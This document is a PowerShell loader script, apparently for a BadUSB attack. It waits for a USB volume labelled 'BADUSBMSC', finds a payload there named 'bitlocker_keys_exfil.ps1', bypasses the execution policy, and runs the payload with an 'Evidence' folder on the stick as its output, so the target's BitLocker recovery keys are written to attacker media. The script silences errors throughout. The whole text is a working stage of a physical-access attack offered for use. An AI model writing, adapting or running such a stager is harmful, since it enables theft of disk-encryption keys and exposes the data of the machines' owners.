$ErrorActionPreference='SilentlyContinue'
$names=@('bitlocker_keys_exfil.ps1', '01_bitlocker_keys.ps1')
$dest=$null
$letter=$null
Write-Host 'Waiting 150s for BADUSBMSC...'
for($i=0;$i -lt 150;$i++){
  try{
    $v=Get-Volume -FileSystemLabel 'BADUSBMSC' -EA SilentlyContinue | Select -First 1
    if($v -and $v.DriveLetter){$letter=([string]$v.DriveLetter).Trim().TrimEnd(':')+':'}
  }catch{$letter=$null}
  if(-not $letter){
    try{
      foreach($d in @(Get-CimInstance Win32_LogicalDisk)){
        if($d.DeviceID -and (($d.VolumeName+'').Trim() -eq 'BADUSBMSC')){$letter=$d.DeviceID;break}
      }
    }catch{}
  }
  if($letter){
    foreach($n in $names){
      foreach($p in @(($letter+'\payloads\'+$n),($letter+'\'+$n))){
        if(Test-Path $p){$dest=$p;break}
      }
      if($dest){break}
    }
    if($dest){break}
  }
  Start-Sleep 1
}
if(-not $dest){
  Write-Host 'FAIL: no BADUSBMSC payload. No host writes.'
  Start-Sleep 20
  exit 2
}
Set-ExecutionPolicy Bypass -Scope Process -Force
& $dest -EvidenceRoot ($letter+'\Evidence')
